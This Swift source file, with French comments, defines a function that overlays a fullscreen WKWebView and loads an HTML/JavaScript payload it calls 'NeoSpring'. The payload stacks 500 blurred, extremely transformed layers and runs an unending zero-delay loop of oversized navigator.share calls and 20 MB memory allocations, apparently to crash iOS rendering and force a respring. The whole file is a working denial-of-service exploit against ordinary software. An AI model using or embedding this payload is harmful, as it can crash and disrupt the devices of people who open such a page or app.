import UIKit
import WebKit

// La fonction est globale (pas dans une struct) pour être accessible partout
func triggerRespring() {
    // 1. Trouver la fenêtre principale
    guard let window = UIApplication.shared.connectedScenes
        .compactMap({ $0 as? UIWindowScene })
        .flatMap({ $0.windows })
        .first(where: { $0.isKeyWindow }) else {
        print("[Respring] No key window found.")
        return
    }

    // 2. Créer la WKWebView (plein écran, opaque, noir)
    let webView = WKWebView(frame: window.bounds)
    webView.isOpaque = true
    webView.backgroundColor = .black
    webView.scrollView.isScrollEnabled = false
    webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
    window.addSubview(webView)

    // 3. Le payload HTML/JS de NeoSpring
    let neospringHTML = """
    <!DOCTYPE html>
    <html>
    <head>
    <meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
    <style>
        body { margin: 0; padding: 0; background: #000; overflow: hidden; }
        .container { perspective: 1px; perspective-origin: 9999999% 9999999%; }
        .layer {
            position: absolute;
            width: 100vw;
            height: 100vh;
            backdrop-filter: blur(100px);
            -webkit-backdrop-filter: blur(100px);
            transform: translate3d(100000px, 100000px, 0px) rotateY(90deg);
            opacity: 0.99;
        }
    </style>
    </head>
    <body>
    <div class="container" id="container"></div>
    <script>
        const container = document.getElementById('container');
        for (let i = 0; i < 500; i++) {
            let d = document.createElement('div');
            d.className = 'layer';
            d.style.transform = 'translate3d(100000px, 100000px, ' + i + 'px) rotateY(90deg)';
            container.appendChild(d);
        }
        setInterval(function() {
            try {
                navigator.share({ title: 'R', text: 'R'.repeat(100000) });
            } catch(e) {}
            let x = new Uint8Array(1024 * 1024 * 20);
            crypto.getRandomValues(x);
        }, 0);
    </script>
    </body>
    </html>
    """

    // 4. Charger le HTML
    webView.loadHTMLString(neospringHTML, baseURL: nil)
    print("[Respring] NeoSpring payload loaded.")
}
